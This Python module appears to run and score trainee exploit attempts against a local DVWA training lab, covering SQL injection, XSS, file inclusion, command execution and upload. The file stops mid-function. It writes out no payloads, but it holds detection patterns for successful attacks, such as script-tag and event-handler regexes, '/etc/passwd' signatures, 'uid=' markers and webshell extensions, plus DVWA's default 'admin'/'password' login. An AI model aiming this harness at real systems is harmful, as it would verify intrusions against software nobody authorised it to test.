import hashlib
import html
import inspect
import os
import re
import threading
import time
from contextlib import contextmanager
from dataclasses import dataclass
from functools import lru_cache
from typing import Dict, Iterator, List, Optional, Tuple
from urllib.parse import parse_qs, urljoin, urlparse

import httpx
from fastapi import HTTPException

DVWA_BASE_URL = os.getenv("DVWA_BASE_URL", "http://127.0.0.1:8081").rstrip("/")
DVWA_USERNAME = os.getenv("DVWA_USERNAME", "admin")
DVWA_PASSWORD = os.getenv("DVWA_PASSWORD", "password")
DVWA_TIMEOUT = float(os.getenv("DVWA_TIMEOUT", "6.0"))
MAX_DVWA_RESPONSE_BYTES = 262_144

_GLOBAL_DVWA_MAX = max(1, int(os.getenv("DVWA_MAX_GLOBAL_CONCURRENCY", "8")))
_USER_DVWA_MAX = max(1, int(os.getenv("DVWA_MAX_USER_CONCURRENCY", "2")))
_MAX_DVWA_SEM_ENTRIES = 10_000
_GLOBAL_DVWA_SEM = threading.BoundedSemaphore(_GLOBAL_DVWA_MAX)
_USER_DVWA_SEMS: Dict[str, threading.BoundedSemaphore] = {}
_USER_DVWA_LAST_SEEN: Dict[str, float] = {}
_USER_DVWA_LOCK = threading.Lock()
_XSS_S_LOCK = threading.Lock()

_HEALTH_CACHE_TTL = 8.0
_HEALTH_CACHE_LOCK = threading.Lock()
_HEALTH_FETCH_LOCK = threading.Lock()
_HEALTH_CACHE: Optional[Tuple[float, Dict[str, object]]] = None


@contextmanager
def acquire_dvwa_slot(user_key: str) -> Iterator[None]:
    """Acquire per-user and global DVWA execution semaphores with bounded user tracking and split 429 messages."""
    key = (user_key or "anonymous").strip() or "anonymous"
    now = time.time()
    with _USER_DVWA_LOCK:
        if len(_USER_DVWA_SEMS) >= _MAX_DVWA_SEM_ENTRIES and key not in _USER_DVWA_SEMS:
            stale_keys = [
                k for k, ts in _USER_DVWA_LAST_SEEN.items() if now - ts > 1800.0
            ]
            for sk in stale_keys:
                _USER_DVWA_SEMS.pop(sk, None)
                _USER_DVWA_LAST_SEEN.pop(sk, None)
            while len(_USER_DVWA_SEMS) >= _MAX_DVWA_SEM_ENTRIES:
                oldest = min(_USER_DVWA_LAST_SEEN, key=_USER_DVWA_LAST_SEEN.get, default=None)
                if oldest is None:
                    break
                _USER_DVWA_SEMS.pop(oldest, None)
                _USER_DVWA_LAST_SEEN.pop(oldest, None)
        user_sem = _USER_DVWA_SEMS.get(key)
        if user_sem is None:
            user_sem = threading.BoundedSemaphore(_USER_DVWA_MAX)
            _USER_DVWA_SEMS[key] = user_sem
        _USER_DVWA_LAST_SEEN[key] = now

    if not user_sem.acquire(timeout=2.0):
        raise HTTPException(
            status_code=429,
            detail="Another lab run is still finishing on your account — wait a moment and retry.",
            headers={"Retry-After": "3"},
        )
    try:
        if not _GLOBAL_DVWA_SEM.acquire(timeout=2.0):
            raise HTTPException(
                status_code=429,
                detail="Lab range is busy with other trainees — your run was not scored. Retry in ~3s.",
                headers={"Retry-After": "3"},
            )
        try:
            yield
        finally:
            _GLOBAL_DVWA_SEM.release()
    finally:
        user_sem.release()


def _validate_no_crlf(value: str, field_name: str = "payload") -> str:
    """Reject CR/LF/NUL characters in user-controlled values sent to DVWA."""
    if not isinstance(value, str):
        raise ValueError(f"{field_name} must be a string")
    if "\r" in value or "\n" in value or "\x00" in value:
        raise ValueError(f"Invalid control characters (CR/LF/NUL) in {field_name}")
    return value


def _safe_resp_text(resp: httpx.Response) -> str:
    """Return response text bounded to MAX_DVWA_RESPONSE_BYTES to avoid memory bloat."""
    content = getattr(resp, "content", None)
    if isinstance(content, (bytes, bytearray)) and len(content) > MAX_DVWA_RESPONSE_BYTES:
        encoding = getattr(resp, "encoding", None) or "utf-8"
        return bytes(content[:MAX_DVWA_RESPONSE_BYTES]).decode(encoding, errors="replace")
    text = getattr(resp, "text", "") or ""
    if len(text.encode("utf-8", errors="replace")) > MAX_DVWA_RESPONSE_BYTES:
        return text[:MAX_DVWA_RESPONSE_BYTES]
    return text


def _follow_safe_internal_redirect(
    client: httpx.Client, resp: httpx.Response, max_hops: int = 3
) -> httpx.Response:
    """Follow redirects strictly within the configured DVWA origin."""
    base_parsed = urlparse(_get_base_url())
    current = resp
    for _ in range(max_hops):
        if current.status_code not in (301, 302, 303, 307, 308):
            return current
        location = current.headers.get("location")
        if not location:
            return current
        target = urljoin(str(current.url), location)
        parsed = urlparse(target)
        if parsed.scheme != base_parsed.scheme or parsed.netloc != base_parsed.netloc:
            raise RuntimeError(f"Blocked unsafe redirect outside DVWA origin: {target}")
        path_with_query = parsed.path or "/"
        if parsed.query:
            path_with_query = f"{path_with_query}?{parsed.query}"
        current = client.get(path_with_query, follow_redirects=False)
    return current

VALID_MODULES = frozenset(
    {
        "sqli",
        "xss_r",
        "xss_s",
        "xss_d",
        "fi",
        "exec",
        "sqli_blind",
        "upload",
        "weak_id",
        "csrf",
        "brute",
        "csp",
        "captcha",
        "javascript",
    }
)
VALID_LEVELS = frozenset({"low", "medium", "high", "impossible"})

_MODULE_ORDER_REGEX = re.compile(
    r"(?:^|/)(sqli_blind|sqli|xss_r|xss_s|xss_d|weak_id|upload|brute|csrf|exec|csp|javascript|captcha|fi)(?:/|$|\?)"
)
_USER_TOKEN_RE = re.compile(
    r"<input[^>]*\bname=['\"]user_token['\"][^>]*\bvalue=['\"]([^'\"]*)['\"]"
    r"|<input[^>]*\bvalue=['\"]([^'\"]*)['\"][^>]*\bname=['\"]user_token['\"]",
    re.IGNORECASE,
)
_CODE_BLOCK_RE = re.compile(
    r"<div\s+id=[\"']code[\"'][^>]*>.*?<code[^>]*>(.*?)</code>",
    re.IGNORECASE | re.DOTALL,
)
_VULN_AREA_RE = re.compile(
    r"<div\s+class=[\"']vulnerable_code_area[\"'][^>]*>(.*?)</div>\s*<br",
    re.IGNORECASE | re.DOTALL,
)
_PRE_BLOCK_RE = re.compile(r"<pre[^>]*>(.*?)</pre>", re.IGNORECASE | re.DOTALL)
_GUESTBOOK_RE = re.compile(
    r"<div\s+id=[\"']guestbook_comments[\"'][^>]*>(.*?)</div>",
    re.IGNORECASE | re.DOTALL,
)


@dataclass
class DvwaCheckResult:
    matched: bool
    verification_mode: str
    http_status: Optional[int]
    security_level: str
    evidence: str
    wire_trace: Optional[dict] = None


def _mask_cookie_header(raw_cookie: str) -> str:
    return re.sub(r"(PHPSESSID=)[^;\s]+", r"\1[redacted]", raw_cookie, flags=re.IGNORECASE)


def _build_wire_trace(
    resp: httpx.Response,
    request_body_preview: str = "",
    latency_ms: float = 0.0,
) -> dict:
    req = getattr(resp, "request", None)
    req_headers: Dict[str, str] = {}
    if req is not None:
        for k, v in req.headers.items():
            kl = k.lower()
            if kl in {"cookie", "authorization"}:
                req_headers[k] = _mask_cookie_header(v) if kl == "cookie" else "[redacted]"
            elif kl in {"host", "user-agent", "content-type", "referer", "accept"}:
                req_headers[k] = v[:180]
    resp_headers: Dict[str, str] = {}
    for key in ("content-type", "content-security-policy", "x-xss-protection", "location", "server", "cache-control"):
        val = resp.headers.get(key)
        if val:
            resp_headers[key] = val[:240]
    set_cookies = resp.headers.get_list("set-cookie")
    body_text = ""
    safe_text = _safe_resp_text(resp)
    if safe_text:
        vuln_match = _VULN_AREA_RE.search(safe_text)
        source_html = vuln_match.group(1) if vuln_match else safe_text
        body_text = _clean_html_text(source_html, max_len=600)
    return {
        "request_method": req.method if req is not None else "GET",
        "request_url": str(req.url) if req is not None else "",
        "request_headers": req_headers,
        "request_body_preview": (request_body_preview or "")[:240],
        "response_status": resp.status_code,
        "status_code": resp.status_code,
        "body_bytes": len(getattr(resp, "content", b"") or b""),
        "response_headers": resp_headers,
        "set_cookies": [sc[:160] for sc in set_cookies[:5]],
        "body_snippet": body_text,
        "latency_ms": round(latency_ms, 1),
    }


def _get_base_url() -> str:
    return os.getenv("DVWA_BASE_URL", DVWA_BASE_URL).rstrip("/")


def _get_username() -> str:
    return os.getenv("DVWA_USERNAME", DVWA_USERNAME)


def _get_password() -> str:
    return os.getenv("DVWA_PASSWORD", DVWA_PASSWORD)


def _get_timeout() -> float:
    return float(os.getenv("DVWA_TIMEOUT", str(DVWA_TIMEOUT)))


def _normalize_security_level(security_level: Optional[str]) -> str:
    level = (security_level or "low").strip().lower()
    return level if level in VALID_LEVELS else "low"


def resolve_dvwa_module(page_ref: str) -> Optional[str]:
    """Map a challenge's dvwa_page_ref to one of the 12 canonical DVWA module keys."""
    if not page_ref:
        return None
    raw = page_ref.strip().lower()
    parsed = urlparse(raw)
    path = parsed.path or raw
    segments = [seg for seg in path.split("/") if seg]
    if "vulnerabilities" in segments:
        idx = segments.index("vulnerabilities")
        if idx + 1 < len(segments) and segments[idx + 1] in VALID_MODULES:
            return segments[idx + 1]
        return None
    if len(segments) == 1 and segments[0] in VALID_MODULES:
        return segments[0]
    match = _MODULE_ORDER_REGEX.search(path)
    if match and match.group(1) in VALID_MODULES:
        return match.group(1)
    return None


def _extract_user_token(html_text: str) -> Optional[str]:
    match = _USER_TOKEN_RE.search(html_text or "")
    if not match:
        return None
    return match.group(1) if match.group(1) is not None else match.group(2)


def _clean_html_text(raw_html: str, max_len: int = 320) -> str:
    text = re.sub(r"<br\s*/?>", "\n", raw_html or "", flags=re.IGNORECASE)
    text = re.sub(r"<[^>]+>", "", text)
    text = html.unescape(text).replace("\xa0", " ")
    text = re.sub(r"[ \t]+", " ", text)
    text = re.sub(r"\n{2,}", "\n", text).strip()
    if len(text) > max_len:
        return text[: max_len - 3] + "..."
    return text


def _extract_pre_evidence(html_text: str, fallback: str = "") -> str:
    blocks = _PRE_BLOCK_RE.findall(html_text or "")
    if blocks:
        cleaned = " | ".join(_clean_html_text(b, max_len=160) for b in blocks[:3] if b.strip())
        if cleaned:
            return cleaned[:320]
    return fallback


def _set_security_cookie(client: httpx.Client, security_level: str) -> None:
    level = _validate_no_crlf(_normalize_security_level(security_level), "security_level")
    found = False
    for cookie in list(client.cookies.jar):
        if cookie.name == "security":
            cookie.value = level
            found = True
    if not found:
        host = urlparse(_get_base_url()).hostname or ""
        client.cookies.set("security", level, domain=host, path="/")


def _is_setup_page(resp: httpx.Response) -> bool:
    return "/setup.php" in str(resp.url) or "Create / Reset Database" in _safe_resp_text(resp)


def _initialize_dvwa_db(client: httpx.Client, setup_resp: httpx.Response) -> httpx.Response:
    """Submit DVWA's /setup.php database creation form and return a fresh GET /login.php response."""
    setup_token = _extract_user_token(_safe_resp_text(setup_resp))
    setup_data = {"create_db": "Create / Reset Database"}
    if setup_token:
        setup_data["user_token"] = setup_token
    setup_post = client.post("/setup.php", data=setup_data, follow_redirects=False)
    _follow_safe_internal_redirect(client, setup_post)
    login_resp = client.get("/login.php", follow_redirects=False)
    return _follow_safe_internal_redirect(client, login_resp)


def _submit_dvwa_login(client: httpx.Client, login_page: httpx.Response) -> httpx.Response:
    login_token = _extract_user_token(_safe_resp_text(login_page))
    login_data = {
        "username": _get_username(),
        "password": _get_password(),
        "Login": "Login",
    }
    if login_token:
        login_data["user_token"] = login_token
    post_resp = client.post("/login.php", data=login_data, follow_redirects=False)
    return _follow_safe_internal_redirect(client, post_resp)


@contextmanager
def _create_dvwa_session(
    security_level: str = "low", timeout: Optional[float] = None
) -> Iterator[httpx.Client]:
    """Yield an isolated authenticated DVWA httpx.Client at the requested security tier."""
    level = _normalize_security_level(security_level)
    with httpx.Client(
        base_url=_get_base_url(),
        follow_redirects=False,
        timeout=timeout if timeout is not None else _get_timeout(),
    ) as client:
        resp = _follow_safe_internal_redirect(client, client.get("/login.php", follow_redirects=False))
        if _is_setup_page(resp):
            resp = _initialize_dvwa_db(client, resp)

        final_resp = _submit_dvwa_login(client, resp)
        if _is_setup_page(final_resp):
            login_page = _initialize_dvwa_db(client, final_resp)
            final_resp = _submit_dvwa_login(client, login_page)

        if "/login.php" in str(final_resp.url) or "logout.php" not in _safe_resp_text(final_resp):
            raise RuntimeError(f"DVWA authentication did not complete (final_url={final_resp.url})")

        _set_security_cookie(client, level)
        yield client


def clear_dvwa_health_cache() -> None:
    """Clear cached DVWA health response (for tests)."""
    global _HEALTH_CACHE
    with _HEALTH_CACHE_LOCK:
        _HEALTH_CACHE = None


def _probe_dvwa_health_live(base_url: str, timeout: float) -> Dict[str, object]:
    try:
        with httpx.Client(base_url=base_url, follow_redirects=False, timeout=timeout) as client:
            resp = _follow_safe_internal_redirect(client, client.get("/login.php", follow_redirects=False))
            if resp.status_code >= 500:
                return {
                    "status": "offline",
                    "reachable": False,
                    "initialized": False,
                    "base_url": base_url,
                }
            final_url = str(resp.url)
            safe_text = _safe_resp_text(resp)
            if "/setup.php" in final_url or "Create / Reset Database" in safe_text:
                return {
                    "status": "setup_required",
                    "reachable": True,
                    "initialized": False,
                    "base_url": base_url,
                }
            if resp.status_code == 200 and (
                "login.php" in final_url or 'name="username"' in safe_text or "DVWA" in safe_text
            ):
                return {
                    "status": "ok",
                    "reachable": True,
                    "initialized": True,
                    "base_url": base_url,
                }
            return {
                "status": "offline",
                "reachable": False,
                "initialized": False,
                "base_url": base_url,
            }
    except Exception:
        return {
            "status": "offline",
            "reachable": False,
            "initialized": False,
            "base_url": base_url,
        }


def check_dvwa_health(force: bool = False) -> Dict[str, object]:
    """Probe DVWA reachability with a singleflight 8s TTL cache (bypassed only by admin ?force=1)."""
    global _HEALTH_CACHE
    now = time.monotonic()
    if not force:
        with _HEALTH_CACHE_LOCK:
            if _HEALTH_CACHE is not None:
                cached_at, cached_payload = _HEALTH_CACHE
                age = now - cached_at
                if age < _HEALTH_CACHE_TTL:
                    return {**cached_payload, "cached": True, "cache_age_seconds": max(0, int(age))}

    with _HEALTH_FETCH_LOCK:
        now = time.monotonic()
        if not force:
            with _HEALTH_CACHE_LOCK:
                if _HEALTH_CACHE is not None:
                    cached_at, cached_payload = _HEALTH_CACHE
                    age = now - cached_at
                    if age < _HEALTH_CACHE_TTL:
                        return {**cached_payload, "cached": True, "cache_age_seconds": max(0, int(age))}

        base_url = _get_base_url()
        timeout = min(_get_timeout(), 3.0)
        fresh = _probe_dvwa_health_live(base_url, timeout)
        with _HEALTH_CACHE_LOCK:
            _HEALTH_CACHE = (time.monotonic(), fresh)
        return {**fresh, "cached": False, "cache_age_seconds": 0}


@lru_cache(maxsize=64)
def _fetch_dvwa_source_cached(module_key: str, security_level: str) -> str:
    with _create_dvwa_session("low") as client:
        resp = client.get(
            "/vulnerabilities/view_source.php",
            params={"id": module_key, "security": security_level},
        )
        resp.raise_for_status()
        match = _CODE_BLOCK_RE.search(resp.text)
        if not match:
            raise ValueError(f"No source code block returned for {module_key}/{security_level}")
        raw_code = match.group(1)
        cleaned = re.sub(r"<br\s*/?>", "\n", raw_code, flags=re.IGNORECASE)
        cleaned = re.sub(r"<[^>]+>", "", cleaned)
        cleaned = html.unescape(cleaned).replace("\xa0", " ").replace("\r\n", "\n").strip()
        if not cleaned:
            raise ValueError(f"Empty source code block returned for {module_key}/{security_level}")
        return cleaned


def fetch_dvwa_source(module_key: str, security_level: str) -> Optional[str]:
    """Fetch and parse clean PHP handler source from DVWA's view_source.php."""
    mod = (module_key or "").strip().lower()
    level = _normalize_security_level(security_level)
    if mod not in VALID_MODULES or level not in VALID_LEVELS:
        return None
    try:
        return _fetch_dvwa_source_cached(mod, level)
    except Exception:
        return None


@lru_cache(maxsize=32)
def _fetch_all_dvwa_sources_cached(module_key: str) -> Tuple[Tuple[str, str], ...]:
    items = []
    with _create_dvwa_session("low") as client:
        for tier in ("low", "medium", "high", "impossible"):
            try:
                resp = client.get(
                    "/vulnerabilities/view_source.php",
                    params={"id": module_key, "security": tier},
                )
                resp.raise_for_status()
                match = _CODE_BLOCK_RE.search(resp.text)
                if match:
                    raw_code = match.group(1)
                    cleaned = re.sub(r"<br\s*/?>", "\n", raw_code, flags=re.IGNORECASE)
                    cleaned = re.sub(r"<[^>]+>", "", cleaned)
                    cleaned = html.unescape(cleaned).replace("\xa0", " ").replace("\r\n", "\n").strip()
                    if cleaned:
                        items.append((tier, cleaned))
                        continue
                if module_key == "javascript" and tier == "impossible":
                    items.append(
                        (
                            tier,
                            "// DVWA Impossible: You can never trust client-side JavaScript.\n"
                            "// Generate and verify HMAC/session tokens strictly on the server.",
                        )
                    )
            except Exception:
                continue
    return tuple(items)


def fetch_all_dvwa_sources(module_key: str) -> Dict[str, str]:
    """Fetch low, medium, high, and impossible source handlers in a single cached DVWA session."""
    mod = (module_key or "").strip().lower()
    if mod not in VALID_MODULES:
        return {}
    try:
        return dict(_fetch_all_dvwa_sources_cached(mod))
    except Exception:
        return {}


def _run_sqli(
    client: httpx.Client,
    payload: str,
    level: str,
    overrides: Optional[dict] = None,
) -> DvwaCheckResult:
    page = client.get("/vulnerabilities/sqli/")
    data = {"id": payload, "Submit": "Submit"}
    token = _extract_user_token(page.text)
    if token:
        data["user_token"] = token
    explicit_method = ((overrides or {}).get("method") or "").upper()
    if level == "high":
        client.post("/vulnerabilities/sqli/session-input.php", data=data)
        resp = client.get("/vulnerabilities/sqli/")
        req_preview = f"session-input id={payload}"
    elif level == "medium" or explicit_method == "POST":
        resp = client.post("/vulnerabilities/sqli/", data=data)
        req_preview = f"id={payload}&Submit=Submit"
    else:
        resp = client.get("/vulnerabilities/sqli/", params=data)
        req_preview = ""
    hits = resp.text.count("First name:")
    lowered = payload.lower()
    has_sqli_syntax = any(
        tok in lowered for tok in ("'", '"', " or ", "union", "--", "#", "1=1")
    )
    matched = hits >= 2 or (level == "high" and hits >= 1 and has_sqli_syntax)
    evidence = _extract_pre_evidence(
        resp.text,
        fallback=f"Returned {hits} user row(s) on DVWA sqli ({level}).",
    )
    if matched:
        evidence = f"Returned {hits} database rows: {evidence}"
    elif hits == 0 and "error in your SQL syntax" in resp.text:
        evidence = _extract_pre_evidence(resp.text, fallback="SQL syntax error returned without multi-row dump.")
    elif not evidence:
        evidence = f"Query returned {hits} row(s) under '{level}' security."
    return DvwaCheckResult(
        matched,
        "dvwa_live",
        resp.status_code,
        level,
        evidence,
        wire_trace=_build_wire_trace(resp, request_body_preview=req_preview),
    )


_UNESCAPED_XSS_RE = re.compile(
    r"<\s*(?:script|svg|iframe|object|embed|body)\b"
    r"|<[a-z][a-z0-9]*\b[^>]*\bon[a-z]+\s*="
    r"|<\s*a\b[^>]*\bhref\s*=\s*['\"]?\s*javascript:",
    re.IGNORECASE,
)


def _has_unescaped_xss(html_fragment: str) -> bool:
    """Return True only when raw unescaped executable HTML/JS tags or event handlers exist."""
    if not html_fragment:
        return False
    return bool(_UNESCAPED_XSS_RE.search(html_fragment))


def _run_xss_r(client: httpx.Client, payload: str, level: str) -> DvwaCheckResult:
    page = client.get("/vulnerabilities/xss_r/")
    params = {"name": payload}
    token = _extract_user_token(page.text)
    if token:
        params["user_token"] = token
    resp = client.get("/vulnerabilities/xss_r/", params=params)
    hello_match = re.search(r"<pre>\s*Hello\s*(.*?)</pre>", resp.text, re.IGNORECASE | re.DOTALL)
    rendered = hello_match.group(1) if hello_match else ""
    matched = _has_unescaped_xss(rendered)
    evidence = (
        f"Reflected output: Hello {_clean_html_text(rendered, 180)} (unescaped XSS={matched})"
        if hello_match
        else f"No reflected <pre>Hello ...</pre> sink rendered under '{level}' security."
    )
    return DvwaCheckResult(
        matched,
        "dvwa_live",
        resp.status_code,
        level,
        evidence,
        wire_trace=_build_wire_trace(resp),
    )


def _run_xss_s(
    client: httpx.Client,
    payload: str,
    level: str,
    overrides: Optional[dict] = None,
) -> DvwaCheckResult:
    if not _XSS_S_LOCK.acquire(timeout=8.0):
        raise HTTPException(
            status_code=429,
            detail="Stored XSS lab guestbook is busy with another trainee — your run was not scored. Retry in ~3s.",
            headers={"Retry-After": "3"},
        )
    try:
        try:
            # Clear stale rows before inserting this nonce-scoped entry so concurrent trainees never cross-read
            pre_page = client.get("/vulnerabilities/xss_s/")
            pre_token = _extract_user_token(pre_page.text)
            pre_clear = {"btnClear": "Clear Guestbook"}
            if pre_token:
                pre_clear["user_token"] = pre_token
            client.post("/vulnerabilities/xss_s/", data=pre_clear)

            page = client.get("/vulnerabilities/xss_s/")
            stripped = payload.strip()
            txt_name = stripped
            mtx_message = stripped
            if "txtName=" in stripped or "mtxMessage=" in stripped:
                qs = parse_qs(stripped.lstrip("?"))
                txt_name = (qs.get("txtName") or [stripped])[0]
                mtx_message = (qs.get("mtxMessage") or [stripped])[0]
            data = {
                "txtName": txt_name[:96] or f"cf_{int(time.time() * 1000) % 100000}",
                "mtxMessage": mtx_message,
                "btnSign": "Sign Guestbook",
            }
            token = _extract_user_token(page.text)
            if token:
                data["user_token"] = token
            resp = client.post("/vulnerabilities/xss_s/", data=data)
            gb_blocks = _GUESTBOOK_RE.findall(resp.text)
            comments_html = "\n".join(gb_blocks)
            matched = _has_unescaped_xss(comments_html)
            evidence = (
                f"Guestbook sink rendered (unescaped XSS={matched}): {_clean_html_text(comments_html, 200)}"
                if comments_html
                else f"Guestbook submission did not persist raw markup under '{level}' security."
            )
            return DvwaCheckResult(
                matched,
                "dvwa_live",
                resp.status_code,
                level,
                evidence,
                wire_trace=_build_wire_trace(resp, request_body_preview=f"txtName={data['txtName']}&mtxMessage={data['mtxMessage'][:120]}"),
            )
        finally:
            try:
                clear_page = client.get("/vulnerabilities/xss_s/")
                clear_data = {"btnClear": "Clear Guestbook"}
                clear_token = _extract_user_token(clear_page.text)
                if clear_token:
                    clear_data["user_token"] = clear_token
                client.post("/vulnerabilities/xss_s/", data=clear_data)
            except Exception:
                pass
    finally:
        _XSS_S_LOCK.release()


def _run_xss_d(
    client: httpx.Client,
    payload: str,
    level: str,
    overrides: Optional[dict] = None,
) -> DvwaCheckResult:
    raw = payload.strip()
    query_val = raw
    fragment_val = ""
    if "#" in raw:
        query_val, fragment_val = raw.split("#", 1)
    send_params = {"default": query_val} if query_val else {"default": "English"}
    resp = client.get(
        "/vulnerabilities/xss_d/",
        params=send_params,
        follow_redirects=False,
    )
    active_vector = fragment_val if fragment_val else query_val
    lowered_vec = active_vector.lower()
    dangerous = any(
        marker in lowered_vec
        for marker in ("<script", "javascript:", "onerror=", "onload=", "onfocus=", "<svg", "<img")
    )
    decodes_uri = "decodeuri(lang)" in resp.text.lower()
    not_redirected = resp.status_code == 200
    matched = dangerous and not_redirected and decodes_uri
    if resp.status_code in (301, 302, 303, 307, 308):
        location = resp.headers.get("location", "")
        evidence = f"Server blocked unwhitelisted input with HTTP {resp.status_code} redirect to '{location}'."
    elif not decodes_uri:
        evidence = "Client-side decodeURI(lang) disabled on impossible tier; URI payload stays encoded."
    elif not dangerous:
        evidence = f"HTTP {resp.status_code} returned, but payload contains no active DOM XSS vector."
    else:
        evidence = f"HTTP {resp.status_code} accepted payload into DOM sink with active decodeURI(lang)."
    return DvwaCheckResult(
        matched,
        "dvwa_live",
        resp.status_code,
        level,
        evidence,
        wire_trace=_build_wire_trace(resp),
    )


def _run_fi(client: httpx.Client, payload: str, level: str) -> DvwaCheckResult:
    resp = client.get("/vulnerabilities/fi/", params={"page": payload})
    text = _safe_resp_text(resp)
    blocked = "ERROR: File not found!" in text
    disclosed = any(
        sig in text for sig in ("root:x:0:0:", "daemon:x:", "/bin/bash", "/usr/sbin/nologin", "<?php")
    )
    matched = disclosed and not blocked
    if blocked:
        evidence = f"LFI blocked under '{level}' security: ERROR: File not found!"
    elif matched:
        snippet = next(
            (line.strip() for line in text.splitlines() if "root:x:0:0:" in line or "daemon:x:" in line),
            "Target file contents disclosed in response.",
        )
        evidence = f"Disclosed file content: {snippet[:200]}"
    else:
        evidence = f"No sensitive local file contents disclosed (HTTP {resp.status_code})."
    return DvwaCheckResult(
        matched,
        "dvwa_live",
        resp.status_code,
        level,
        evidence,
        wire_trace=_build_wire_trace(resp),
    )


def _run_exec(client: httpx.Client, payload: str, level: str) -> DvwaCheckResult:
    page = client.get("/vulnerabilities/exec/")
    data = {"ip": payload, "Submit": "Submit"}
    token = _extract_user_token(page.text)
    if token:
        data["user_token"] = token
    resp = client.post("/vulnerabilities/exec/", data=data, timeout=max(_get_timeout(), 20.0))
    blocks = _PRE_BLOCK_RE.findall(_safe_resp_text(resp))
    full_pre = "\n".join(_clean_html_text(b, max_len=4000) for b in blocks if b.strip()).strip()
    cmd_markers = ("uid=", "gid=", "www-data", "linux", "root:x:", "groups=")
    matched_lines = [
        line.strip()
        for line in full_pre.splitlines()
        if any(marker in line.lower() for marker in cmd_markers)
    ]
    matched = bool(matched_lines)
    if matched:
        evidence = " | ".join(matched_lines)[:320]
    elif full_pre:
        evidence = full_pre[-320:] if len(full_pre) > 320 else full_pre
    else:
        evidence = f"No command output returned under '{level}' security (HTTP {resp.status_code})."
    return DvwaCheckResult(
        matched,
        "dvwa_live",
        resp.status_code,
        level,
        evidence,
        wire_trace=_build_wire_trace(resp, request_body_preview=f"ip={payload}&Submit=Submit"),
    )


def _run_sqli_blind(
    client: httpx.Client,
    payload: str,
    level: str,
    overrides: Optional[dict] = None,
) -> DvwaCheckResult:
    ov_cookies = (overrides or {}).get("cookies") or {}
    cookie_id = ov_cookies.get("id")
    effective_id = cookie_id if cookie_id is not None else payload
    page = client.get("/vulnerabilities/sqli_blind/")
    data = {"id": effective_id, "Submit": "Submit"}
    token = _extract_user_token(page.text)
    if token:
        data["user_token"] = token
    if level == "medium":
        resp = client.post("/vulnerabilities/sqli_blind/", data=data)
        req_preview = f"id={effective_id}&Submit=Submit"
    elif level == "high":
        _validate_no_crlf(effective_id, "cookie:id")
        host = urlparse(_get_base_url()).hostname or ""
        client.cookies.set("id", effective_id, domain=host, path="/")
        resp = client.get("/vulnerabilities/sqli_blind/")
        req_preview = f"Cookie: id={effective_id}"
    else:
        resp = client.get("/vulnerabilities/sqli_blind/", params=data)
        req_preview = ""
    exists = "User ID exists in the database." in resp.text
    lowered = effective_id.lower()
    has_sqli_syntax = any(
        tok in lowered for tok in ("'", '"', " union ", " or ", " and ", "--", "#", "sleep(", "benchmark(")
    )
    matched = exists and has_sqli_syntax
    evidence = _extract_pre_evidence(
        resp.text,
        fallback=f"HTTP {resp.status_code} response from sqli_blind under '{level}' security.",
    )
    if exists and not has_sqli_syntax:
        evidence = f"{evidence} (Benign non-injection lookup; SQLi operator required)."
    return DvwaCheckResult(
        matched,
        "dvwa_live",
        resp.status_code,
        level,
        evidence,
        wire_trace=_build_wire_trace(resp, request_body_preview=req_preview),
    )


_SAFE_UPLOAD_FILENAME_RE = re.compile(r"^[A-Za-z0-9][A-Za-z0-9_.\-]{0,63}$")
_FILE_HEADER_TEMPLATES = {
    "none": b"CYBERFORGE_UPLOAD_PROBE_OK",
    "gif89a": b"GIF89a;CYBERFORGE_UPLOAD_PROBE_OK",
    "png": b"\x89PNG\r\n\x1a\nCYBERFORGE_UPLOAD_PROBE_OK",
    "jpeg": b"\xff\xd8\xff\xe0CYBERFORGE_UPLOAD_PROBE_OK",
}


def _sanitize_upload_basename(raw_name: str) -> Optional[str]:
    cleaned = (raw_name or "").strip()
    if not cleaned or "/" in cleaned or "\\" in cleaned or ".." in cleaned:
        return None
    base = os.path.basename(cleaned)
    if not _SAFE_UPLOAD_FILENAME_RE.fullmatch(base):
        return None
    return base


def _extract_upload_filename_and_mime(
    payload: str,
    overrides: Optional[dict] = None,
) -> Tuple[Optional[str], str, bytes]:
    ov = overrides or {}
    lowered = payload.lower()
    raw_mime = (ov.get("mime_type") or (ov.get("headers") or {}).get("Content-Type") or "").strip()
    if raw_mime:
        _validate_no_crlf(raw_mime, "mime_type")
        mime = raw_mime[:80]
    elif "image/png" in lowered:
        mime = "image/png"
    elif "image/jpeg" in lowered or "image/jpg" in lowered:
        mime = "image/jpeg"
    elif "image/gif" in lowered:
        mime = "image/gif"
    else:
        mime = "application/octet-stream"

    raw_fname = (ov.get("filename") or "").strip()
    if raw_fname:
        _validate_no_crlf(raw_fname, "filename")
        filename = _sanitize_upload_basename(raw_fname)
    else:
        match = re.search(
            r"([A-Za-z0-9_.\-]+\.(?:php[0-9]?|phtml|phar|sh|html|txt|jpg|jpeg|png|gif|exe))",
            payload,
            re.IGNORECASE,
        )
        if match:
            filename = _sanitize_upload_basename(match.group(1))
        elif any(tok in lowered for tok in (".php", "webshell", "shell")):
            filename = "cf_probe.php"
        else:
            filename = None

    raw_hdr = (ov.get("file_header") or "").strip().lower()
    if raw_hdr in _FILE_HEADER_TEMPLATES:
        file_bytes = _FILE_HEADER_TEMPLATES[raw_hdr]
    elif "gif89" in lowered:
        file_bytes = _FILE_HEADER_TEMPLATES["gif89a"]
    elif "\x89png" in lowered or "png_magic" in lowered:
        file_bytes = _FILE_HEADER_TEMPLATES["png"]
    else:
        file_bytes = _FILE_HEADER_TEMPLATES["none"]

    return filename, mime, file_bytes


def _bound_upload_storage_name(filename: str) -> str:
    """Normalize uploaded filename to a fixed overwrite basename per extension to prevent disk exhaustion."""
    lower = filename.lower()
    suffix_match = re.search(r"((?:\.php[0-9]?|\.phtml|\.phar)?\.[a-z0-9]{1,8})$", lower)
    suffix = suffix_match.group(1) if suffix_match else ".txt"
    return f"cf_probe{suffix}"


def _run_upload(
    client: httpx.Client,
    payload: str,
    level: str,
    overrides: Optional[dict] = None,
) -> DvwaCheckResult:
    filename, mime_type, file_bytes = _extract_upload_filename_and_mime(payload, overrides=overrides)
    if not filename:
        return DvwaCheckResult(
            False,
            "dvwa_live",
            200,
            level,
            "Specify an upload filename inside the Upload workbench (or payload) to probe move_uploaded_file().",
        )
    ext = filename.rsplit(".", 1)[-1].lower() if "." in filename else ""
    is_risky_target = ext in {"php", "php5", "phtml", "phar", "sh", "html", "exe"} or ".php." in filename.lower()
    storage_name = _bound_upload_storage_name(filename)
    page = client.get("/vulnerabilities/upload/")
    data = {"Upload": "Upload", "MAX_FILE_SIZE": "100000"}
    token = _extract_user_token(page.text)
